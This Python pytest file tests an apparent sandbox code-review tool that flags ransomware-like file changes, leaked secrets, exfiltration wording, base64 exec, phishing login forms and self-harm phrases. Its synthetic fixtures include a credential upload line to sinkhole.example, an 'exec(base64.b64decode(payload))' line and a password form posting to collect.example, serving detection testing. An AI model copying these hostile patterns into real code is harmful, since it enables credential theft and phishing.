from __future__ import annotations

import json
import re
from typing import Any, Mapping, Sequence

import pytest

from guardian_review_runner.bridge import (
    analysis_payload_bytes,
    build_analysis_payload,
)
from guardian_review_runner.runner import ValidationError, run_analysis
from guardian_review_runner.runtime import RuntimeResult

DECISION_RE = re.compile(
    r"\b(?:is safe to run|appears safe|should be (?:allowed|blocked|permitted|denied)|"
    r"recommend (?:allowing|blocking)|verdict\s*:|decision\s*:)\b",
    re.I,
)


def _result(**overrides) -> RuntimeResult:
    values: dict[str, Any] = {
        "exit_code": 0,
        "timed_out": False,
        "stdout": "",
        "stderr": "",
        "stdout_truncated": False,
        "stderr_truncated": False,
        "duration_ms": 15,
        "container_name": "fake-container",
        "runtime_kind": "fake-disposable-runtime",
        "timed_out_phase": None,
    }
    values.update(overrides)
    return RuntimeResult(**values)


def _payload(**overrides: Any) -> dict[str, Any]:
    base: dict[str, Any] = {
        "files": [
            {"path": "main.py", "content": "print('hello')\n"},
            {"path": "data.txt", "content": "keep"},
        ],
        "command": ["python3", "main.py"],
        "timeout": 10,
    }
    base.update(overrides)
    return base


def _observations(result: Mapping[str, Any], kind: str) -> list[dict[str, Any]]:
    return [obs for obs in result["observations"] if obs["kind"] == kind]


def _assert_note_freedom(notes: Sequence[Mapping[str, Any]]) -> None:
    for note in notes:
        assert note["advisory_only"] is True
        assert note["citations"]
        text = note["text"].lower()
        assert "safe" not in text
        assert "allow" not in text
        assert "block" not in text
        assert not DECISION_RE.search(note["text"])
        for field in (
            "what_code_appears_to_do",
            "alternate_benign_explanation",
            "teaching_hint",
        ):
            value = note.get(field)
            if value:
                assert "safe" not in value.lower()
                assert "allow" not in value.lower()
                assert "block" not in value.lower()
                assert not DECISION_RE.search(value)


def test_mass_deletion_ransom_note_and_encryption_changes_are_high_severity(
    fake_runtime_factory,
):
    files = [
        {"path": "main.py", "content": "print('x')\n"},
        {"path": "a.txt", "content": "a"},
        {"path": "b.txt", "content": "b"},
        {"path": "c.txt", "content": "c"},
    ]

    def behavior(job, prepared, *, stdout_limit, stderr_limit):
        for name in ("a.txt", "b.txt", "c.txt"):
            (prepared.workspace / name).unlink()
        (prepared.workspace / "HOW_TO_DECRYPT_FILES.txt").write_text("synthetic note")
        (prepared.workspace / "a.txt.locked").write_text("locked")
        return _result()

    runtime = fake_runtime_factory(behavior)
    result = run_analysis(_payload(files=files), runtime=runtime)

    mass = _observations(result, "mass_file_deletion")
    assert len(mass) == 1
    assert mass[0]["severity"] == "high"
    assert "3 files" in mass[0]["message"]
    assert len(mass[0]["evidence"]) == 3
    assert all(e["source"] == "filesystem_diff:workspace" for e in mass[0]["evidence"])

    ransom = _observations(result, "ransom_note_indicator")
    assert len(ransom) == 1
    assert ransom[0]["severity"] == "high"
    assert "HOW_TO_DECRYPT_FILES.txt" in ransom[0]["evidence"][0]["excerpt"]

    encryption = _observations(result, "encryption_like_file_changes")
    assert len(encryption) == 1
    assert encryption[0]["severity"] == "high"
    excerpts = " ".join(e["excerpt"] for e in encryption[0]["evidence"])
    assert "a.txt.locked" in excerpts
    assert "encryption-like" in excerpts
    notes = result["contextual_notes"]
    assert any(n["category"] == "mass_file_deletion" for n in notes)
    assert any(n["category"] == "encryption_like_file_changes" for n in notes)
    _assert_note_freedom(notes)


def test_single_ambiguous_enc_file_without_deletions_is_not_flagged(
    fake_runtime_factory,
):
    def behavior(job, prepared, *, stdout_limit, stderr_limit):
        (prepared.workspace / "fixture.enc").write_text("synthetic")
        return _result()

    runtime = fake_runtime_factory(behavior)
    result = run_analysis(_payload(), runtime=runtime)
    assert not _observations(result, "encryption_like_file_changes")
    assert not _observations(result, "ransom_note_indicator")
    assert not _observations(result, "mass_file_deletion")


def test_secret_like_output_is_redacted_and_placeholders_are_ignored(
    fake_runtime_factory,
):
    secret_value = "AbCd1234EfGh5678IjKl9012"
    bearer_value = "gws_sup_" + "abcdefghijklmnopqrstuvwx"
    stdout = (
        "GITHUB_TOKEN=synthetic-placeholder-token\n"
        "AWS_SECRET_ACCESS_KEY=placeholder-not-a-real-secret\n"
        f"AWS_SECRET_ACCESS_KEY={secret_value}\n"
        f"Authorization: Bearer {bearer_value}\n"
    )

    def behavior(job, prepared, *, stdout_limit, stderr_limit):
        return _result(stdout=stdout)

    runtime = fake_runtime_factory(behavior)
    result = run_analysis(_payload(), runtime=runtime)
    secrets = _observations(result, "secret_like_output")
    assert len(secrets) == 2
    assert all(obs["severity"] == "high" for obs in secrets)
    for obs in secrets:
        assert "[redacted]" in obs["evidence"][0]["excerpt"]
        assert secret_value not in json.dumps(obs)
        assert bearer_value not in json.dumps(obs)
    observation_json = json.dumps(result["observations"])
    assert secret_value not in observation_json
    assert bearer_value not in observation_json
    assert "synthetic-placeholder-token" not in observation_json
    assert "placeholder-not-a-real-secret" not in observation_json
    assert any(n["category"] == "secret_like_output" for n in result["contextual_notes"])
    _assert_note_freedom(result["contextual_notes"])


def test_credential_exfil_pattern_marks_attempt_shape_without_claiming_transfer(
    fake_runtime_factory,
):
    secret_value = "AbCd1234EfGh5678IjKl9012"
    line = (
        f"uploading AWS_SECRET_ACCESS_KEY={secret_value} "
        "to https://sinkhole.example/upload"
    )

    def behavior(job, prepared, *, stdout_limit, stderr_limit):
        return _result(stdout=line + "\n")

    runtime = fake_runtime_factory(behavior)
    result = run_analysis(_payload(), runtime=runtime)
    exfil = _observations(result, "credential_exfil_pattern")
    assert len(exfil) == 1
    assert exfil[0]["severity"] == "high"
    assert secret_value not in json.dumps(exfil)
    assert "[redacted]" in exfil[0]["evidence"][0]["excerpt"]
    assert "does not show that data left" in exfil[0]["message"]
    assert "network was disabled" in exfil[0]["message"]
    # A separate non-loopback network attempt wording observation may also be
    # present, but it must not claim a connection succeeded.
    for obs in _observations(result, "network_attempt"):
        assert "does not show that a connection occurred" in obs["message"]


def test_network_attempt_analyzer_ignores_loopback_and_marks_external_wording(
    fake_runtime_factory,
):
    stderr = (
        "requests.get('http://localhost:8000/lab')\n"
        "requests.get('https://example.com/api')\n"
        "Failed to connect to external.example port 443\n"
    )

    def behavior(job, prepared, *, stdout_limit, stderr_limit):
        return _result(exit_code=1, stderr=stderr)

    runtime = fake_runtime_factory(behavior)
    result = run_analysis(_payload(), runtime=runtime)
    attempts = _observations(result, "network_attempt")
    assert len(attempts) == 2
    assert all(obs["severity"] == "info" for obs in attempts)
    assert attempts[0]["evidence"][0]["line"] == 2
    assert attempts[1]["evidence"][0]["line"] == 3
    assert all("does not show that a connection occurred" in o["message"] for o in attempts)
    assert all("example.com" not in o["message"] for o in attempts)
    assert any(n["category"] == "network_attempt" for n in result["contextual_notes"])
    _assert_note_freedom(result["contextual_notes"])


def test_encoded_exec_and_process_exec_indicators(fake_runtime_factory):
    files = [
        {
            "path": "main.py",
            "content": (
                "exec(base64.b64decode(payload))\n"
                "subprocess.run(['echo', 'synthetic'])\n"
            ),
        }
    ]

    def behavior(job, prepared, *, stdout_limit, stderr_limit):
        return _result()

    runtime = fake_runtime_factory(behavior)
    result = run_analysis(_payload(files=files), runtime=runtime)
    encoded = _observations(result, "encoded_exec_indicator")
    process = _observations(result, "process_exec_indicator")
    assert len(encoded) == 1
    assert encoded[0]["severity"] == "high"
    assert encoded[0]["evidence"][0]["source"] == "source_file"
    assert encoded[0]["evidence"][0]["line"] == 1
    assert encoded[0]["evidence"][0]["excerpt"].startswith("main.py: ")
    assert len(process) == 1
    assert process[0]["severity"] == "warning"
    assert process[0]["evidence"][0]["line"] == 2
    _assert_note_freedom(result["contextual_notes"])


def test_age_profile_validation_and_conservative_content_checks(fake_runtime_factory):
    runtime = fake_runtime_factory(lambda *a, **k: _result())
    with pytest.raises(ValidationError, match="age_profile"):
        run_analysis(_payload(age_profile="toddler"), runtime=runtime)
    assert runtime.jobs == []

    files = [
        {
            "path": "main.py",
            "content": (
                "print('do not kill yourself')\n"
                "print('go kill yourself')\n"
                "print('send me your password')\n"
                "print(\"don't tell your parents about this\")\n"
                "print('never share your password')\n"
            ),
        },
        {
            "path": "login.html",
            "content": (
                '<form action="https://collect.example/login" method="post">\n'
                '<input type="password" name="pw">\n'
                "</form>\n"
            ),
        },
    ]

    absent = run_analysis(_payload(files=files), runtime=runtime)
    assert not any(
        obs["kind"] in {
            "self_harm_encouragement",
            "phishing_credential_request",
            "phishing_login_form_pattern",
            "secrecy_request",
        }
        for obs in absent["observations"]
    )
    assert absent["metadata"]["age_profile"] is None
    assert absent["age_profile"] is None

    result = run_analysis(
        _payload(files=files, age_profile="eight12"), runtime=runtime
    )
    assert result["age_profile"] == "eight12"
    assert result["metadata"]["age_profile"] == "eight12"
    self_harm = _observations(result, "self_harm_encouragement")
    assert len(self_harm) == 1
    assert self_harm[0]["evidence"][0]["line"] == 2
    assert self_harm[0]["evidence"][0]["source"] == "source_file"
    assert "Lexical content matching only" in self_harm[0]["message"]
    assert "Advisory evidence only" in self_harm[0]["message"]

    credential = _observations(result, "phishing_credential_request")
    assert len(credential) == 1
    assert credential[0]["evidence"][0]["line"] == 3
    assert "login" in credential[0]["message"].lower()

    secrecy = _observations(result, "secrecy_request")
    assert len(secrecy) == 1
    assert secrecy[0]["evidence"][0]["line"] == 4

    form = _observations(result, "phishing_login_form_pattern")
    assert len(form) == 1
    assert {e["line"] for e in form[0]["evidence"]} == {1, 2}
    assert all(e["excerpt"].startswith("login.html: ") for e in form[0]["evidence"])
    assert all(obs["severity"] == "warning" for obs in self_harm + credential + secrecy + form)
    _assert_note_freedom(result["contextual_notes"])

    payload = build_analysis_payload(result)
    assert payload["metadata"]["age_profile"] == "eight12"
    assert analysis_payload_bytes(payload) <= 32_768
    assert any(obs["kind"] == "self_harm_encouragement" for obs in payload["observations"])
    assert "automatic enforcement action is taken" in json.dumps(payload)


def test_age_profile_checks_runtime_output_with_citations(fake_runtime_factory):
    def behavior(job, prepared, *, stdout_limit, stderr_limit):
        return _result(stdout="you should die\n")

    runtime = fake_runtime_factory(behavior)
    result = run_analysis(_payload(age_profile="teen"), runtime=runtime)
    self_harm = _observations(result, "self_harm_encouragement")
    assert len(self_harm) == 1
    assert self_harm[0]["evidence"][0]["source"] == "stdout"
    assert self_harm[0]["evidence"][0]["line"] == 1
    assert any(n["category"] == "self_harm_encouragement" for n in result["contextual_notes"])


@pytest.mark.parametrize("profile", ["under8", "eight12", "teen"])
def test_all_supported_age_profiles_are_accepted(fake_runtime_factory, profile):
    runtime = fake_runtime_factory(lambda *a, **k: _result())
    result = run_analysis(_payload(age_profile=profile), runtime=runtime)
    assert result["age_profile"] == profile
